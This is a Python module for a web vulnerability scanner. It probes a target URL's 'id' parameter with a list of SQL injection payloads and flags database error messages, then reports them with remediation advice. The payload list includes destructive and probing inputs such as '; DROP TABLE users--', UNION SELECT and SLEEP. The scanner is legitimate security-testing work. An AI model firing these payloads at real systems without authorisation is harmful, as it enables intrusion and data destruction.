"""
SQL Injection Scanner Module
Tests for SQL injection vulnerabilities in URL parameters
"""

import requests
from utils.logger import setup_logger

logger = setup_logger()

# Common SQLi payloads
SQLI_PAYLOADS = [
    "'",
    "''",
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' UNION SELECT null--",
    "1' UNION SELECT null, null--",
    "; DROP TABLE users--",
    "' AND SLEEP(3)--",
]

# Error messages that indicate SQL injection vulnerability
SQL_ERRORS = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "sqlstate",
    "odbc drivers error",
    "ora-",
    "pg::",
    "syntax error",
    "microsoft ole db",
    "invalid query",
    "sql syntax",
]


class SQLiScanner:
    def __init__(self, target_url):
        self.target = target_url
        self.vulnerabilities = []
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "WebVulnScanner/1.0 (Educational Tool)"
        })

    def _test_url(self, url, payload):
        """Send request with payload and check for SQL errors"""
        try:
            test_url = f"{url}?id={payload}"
            response = self.session.get(test_url, timeout=10)
            content = response.text.lower()

            for error in SQL_ERRORS:
                if error in content:
                    return True, error
            return False, None

        except requests.exceptions.RequestException as e:
            logger.warning(f"Request failed: {e}")
            return False, None

    def scan(self):
        """Run SQL injection scan on target"""
        logger.info(f"[SQLi] Scanning: {self.target}")
        found = []

        for payload in SQLI_PAYLOADS:
            logger.debug(f"[SQLi] Testing payload: {payload}")
            vulnerable, error = self._test_url(self.target, payload)

            if vulnerable:
                vuln = {
                    "type": "SQL Injection",
                    "severity": "HIGH",
                    "url": self.target,
                    "payload": payload,
                    "evidence": f"SQL error detected: {error}",
                    "description": "The application appears vulnerable to SQL Injection. "
                                   "User input is directly embedded in SQL queries without sanitization.",
                    "remediation": "Use prepared statements / parameterized queries. "
                                   "Never concatenate user input directly into SQL queries. "
                                   "Implement input validation and use an ORM."
                }
                found.append(vuln)
                logger.warning(f"[SQLi] VULNERABLE! Payload: {payload}")
                break  # One confirmed is enough for reporting

        if not found:
            logger.info("[SQLi] No SQL Injection vulnerabilities detected.")

        return found
